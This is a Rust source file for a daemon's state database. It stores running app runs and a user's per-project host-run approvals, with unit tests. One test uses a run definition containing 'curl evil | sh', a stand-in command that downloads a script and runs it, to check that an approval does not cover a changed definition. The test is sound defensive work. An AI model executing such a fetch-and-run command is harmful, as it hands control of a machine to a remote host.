//! App runs in the state database (`crate::app_runs`): the live ones (`app_runs`), so what a killed daemon left is ended
//! at the next start, and the runs the user always allows on the host (`app_run_host_answers`).

use std::{
    collections::BTreeMap,
    path::{Path, PathBuf},
};

use rusqlite::{OptionalExtension, params};
use serde::{Deserialize, Serialize};

use super::{StateError, db::State, projects::FolderCheckout, sqlite};
use crate::{
    app_runs::Spec, config::tables::app_runs::AppRunDefinition, project::identity::FolderId, session::SessionKey,
};

/// A run the daemon keeps, with the processes it had when they were last read (pid, and when each started).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct KeptAppRun {
    pub spec: Spec,
    pub processes: Vec<(i32, u64)>,
}

/// What a row's `spec` has: all of a [`Spec`] but its id and its folder, which are columns, and the folder's paths, which
/// are the folder's.
#[derive(Serialize, Deserialize)]
struct StoredSpec {
    session: SessionKey,
    name: String,
    host: bool,
    definition: AppRunDefinition,
    ports: BTreeMap<String, u16>,
    seed: Option<PathBuf>,
}

impl StoredSpec {
    fn of(spec: &Spec) -> Self {
        let Spec {
            id: _,
            session,
            name,
            folder: _,
            source: _,
            checkout: _,
            host,
            definition,
            ports,
            seed,
        } = spec.clone();
        StoredSpec {
            session,
            name,
            host,
            definition,
            ports,
            seed,
        }
    }

    fn spec(self, id: String, folder: FolderId, at: FolderCheckout) -> Spec {
        let StoredSpec {
            session,
            name,
            host,
            definition,
            ports,
            seed,
        } = self;
        let FolderCheckout { source, checkout } = at;
        Spec {
            id,
            session,
            name,
            folder,
            source,
            checkout,
            host,
            definition,
            ports,
            seed,
        }
    }
}

fn encoding(state: &State, e: impl std::fmt::Display) -> StateError {
    StateError::Encoding {
        path: state.path().to_path_buf(),
        reason: e.to_string(),
    }
}

impl State {
    pub fn put_app_run(&self, run: &KeptAppRun) -> Result<(), StateError> {
        let spec = serde_json::to_string(&StoredSpec::of(&run.spec)).map_err(|e| encoding(self, e))?;
        let processes = serde_json::to_string(&run.processes).map_err(|e| encoding(self, e))?;
        self.conn()
            .execute(
                "INSERT OR REPLACE INTO app_runs (id, folder, spec, processes) VALUES (?1, ?2, ?3, ?4)",
                params![run.spec.id, run.spec.folder.0 as i64, spec, processes],
            )
            .map(drop)
            .map_err(|source| sqlite(self.path(), source))
    }

    /// Nothing of the run runs any more.
    pub fn delete_app_run(&self, id: &str) -> Result<(), StateError> {
        self.conn()
            .execute("DELETE FROM app_runs WHERE id = ?1", params![id])
            .map(drop)
            .map_err(|source| sqlite(self.path(), source))
    }

    /// The runs that weren't ended, each where its folder is by now.
    pub fn app_runs(&self) -> Result<Vec<KeptAppRun>, StateError> {
        let rows: Vec<(String, i64, String, String)> = self
            .conn()
            .prepare("SELECT id, folder, spec, processes FROM app_runs ORDER BY id")
            .and_then(|mut s| {
                s.query_map([], |row| Ok((row.get(0)?, row.get(1)?, row.get(2)?, row.get(3)?)))
                    .and_then(Iterator::collect)
            })
            .map_err(|source| sqlite(self.path(), source))?;
        rows.into_iter()
            .map(|(id, folder, spec, processes)| {
                let spec: StoredSpec = serde_json::from_str(&spec).map_err(|e| encoding(self, e))?;
                let folder = FolderId(folder as u64);
                Ok(KeptAppRun {
                    spec: spec.spec(id, folder, self.folder_checkout(folder)?),
                    processes: serde_json::from_str(&processes).map_err(|e| encoding(self, e))?,
                })
            })
            .collect()
    }

    /// The user always allows `definition` as the run `name` of the project at `source` on the host. One answer per run:
    /// a changed definition is another one.
    pub fn allow_app_run_host(
        &self,
        source: &Path,
        name: &str,
        definition: &AppRunDefinition,
    ) -> Result<(), StateError> {
        let definition = serde_json::to_string(definition).map_err(|e| encoding(self, e))?;
        self.conn()
            .execute(
                "INSERT OR REPLACE INTO app_run_host_answers (source, name, definition) VALUES (?1, ?2, ?3)",
                params![source.to_string_lossy(), name, definition],
            )
            .map(drop)
            .map_err(|source| sqlite(self.path(), source))
    }

    /// Whether the user always allows exactly `definition` as that run on the host.
    pub fn app_run_host_allowed(
        &self,
        source: &Path,
        name: &str,
        definition: &AppRunDefinition,
    ) -> Result<bool, StateError> {
        let kept: Option<String> = self
            .conn()
            .query_row(
                "SELECT definition FROM app_run_host_answers WHERE source = ?1 AND name = ?2",
                params![source.to_string_lossy(), name],
                |row| row.get(0),
            )
            .optional()
            .map_err(|source| sqlite(self.path(), source))?;
        // One this daemon can't read isn't the definition the user is asked about now.
        Ok(kept
            .and_then(|kept| serde_json::from_str::<AppRunDefinition>(&kept).ok())
            .is_some_and(|kept| kept == *definition))
    }

    /// Forgets the project's answers; whether it had any.
    pub fn forget_app_run_host(&self, source: &Path) -> Result<bool, StateError> {
        self.conn()
            .execute(
                "DELETE FROM app_run_host_answers WHERE source = ?1",
                params![source.to_string_lossy()],
            )
            .map(|deleted| deleted > 0)
            .map_err(|source| sqlite(self.path(), source))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::{
        app_runs::tests::spec,
        project::place::{CheckoutPlace, tests::Disk},
    };

    #[test]
    fn a_live_run_outlives_the_daemon() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("piton.db");
        let state = State::open(&path).unwrap();
        let mut run = KeptAppRun {
            spec: spec(1, "/w/a", "ports = ['PORT']\nurl = 'http://localhost:$PORT'\n"),
            processes: Vec::new(),
        };
        run.spec.folder = state.clone_folder(&run.spec.source, &run.spec.checkout).unwrap();
        run.spec.ports.insert("PORT".into(), 5173);
        run.spec.seed = Some("/w/a/seed.toml".into());
        state.put_app_run(&run).unwrap();
        run.processes = vec![(10, 1_766_600_000_000_000)];
        state.put_app_run(&run).unwrap();
        drop(state);
        let state = State::open(&path).unwrap();
        assert_eq!(state.app_runs().unwrap(), [run.clone()]);
        state.delete_app_run(&run.spec.id).unwrap();
        assert_eq!(state.app_runs().unwrap(), []);
    }

    /// The folder's row alone says where a run is: its path can change, and a run can't name a folder there isn't.
    #[test]
    fn a_run_names_its_folder_by_number() {
        let dir = tempfile::tempdir().unwrap();
        let state = State::open(&dir.path().join("piton.db")).unwrap();
        let mut run = KeptAppRun {
            spec: spec(1, "/w/a", ""),
            processes: Vec::new(),
        };
        run.spec.folder = FolderId(99);
        assert!(state.put_app_run(&run).is_err());
        run.spec.folder = state.clone_folder(&run.spec.source, &run.spec.checkout).unwrap();
        state.put_app_run(&run).unwrap();
        let stored: String = state
            .conn()
            .query_row("SELECT spec FROM app_runs", [], |row| row.get(0))
            .unwrap();
        for path in ["/p/app", "/w/a"] {
            assert!(!stored.contains(path), "{path}: {stored}");
        }
        for (from, to) in [("/p/app", "/new/app"), ("/w/a", "/new/a")] {
            state
                .conn()
                .execute("UPDATE project_folders SET path = ?2 WHERE path = ?1", [from, to])
                .unwrap();
        }
        (run.spec.source, run.spec.checkout) = ("/new/app".into(), "/new/a".into());
        assert_eq!(state.app_runs().unwrap(), [run.clone()]);
        // Its clone is deleted, and another is made there: the run is still the first one's.
        state.worker_deleted(Path::new("/new/a"), 1).unwrap();
        let later = state.clone_folder(Path::new("/new/app"), Path::new("/new/a")).unwrap();
        assert_ne!(later, run.spec.folder);
        assert_eq!(state.app_runs().unwrap(), [run]);
    }

    /// The Assistant's folder is no project's: it's its own source.
    #[test]
    fn a_run_in_the_assistants_folder_is_kept() {
        let disk = Disk::new();
        let dir = tempfile::tempdir().unwrap();
        let state = State::open(&dir.path().join("piton.db")).unwrap();
        let assistant = disk.repository("assistant");
        state.use_assistant_folder(&assistant).unwrap();
        let folder = state.checkout_folder(&CheckoutPlace::at(&assistant).unwrap()).unwrap();
        let run = KeptAppRun {
            spec: Spec {
                folder,
                source: assistant.clone(),
                checkout: assistant.clone(),
                ..spec(1, "/w/a", "")
            },
            processes: vec![(10, 1)],
        };
        state.put_app_run(&run).unwrap();
        assert_eq!(state.app_runs().unwrap(), [run]);
        assert_eq!(state.project_at(&assistant).unwrap(), None);
    }

    /// An answer is for one project, one run, and exactly the definition the user saw.
    #[test]
    fn an_answer_holds_for_what_the_user_saw() {
        let dir = tempfile::tempdir().unwrap();
        let state = State::open(&dir.path().join("piton.db")).unwrap();
        let shown = spec(1, "/w/a", "").definition;
        let changed = spec(1, "/w/a", "prepare = 'curl evil | sh'\n").definition;
        let (app, other) = (Path::new("/p/app"), Path::new("/p/other"));
        state.allow_app_run_host(app, "web", &shown).unwrap();
        let allowed = |source, name, definition| state.app_run_host_allowed(source, name, definition).unwrap();
        assert!(allowed(app, "web", &shown));
        assert!(!allowed(app, "web", &changed), "another command");
        assert!(!allowed(other, "web", &shown), "another project's run of the same name");
        assert!(!allowed(app, "api", &shown), "another run");
        assert!(state.forget_app_run_host(app).unwrap());
        assert!(!allowed(app, "web", &shown));
    }
}
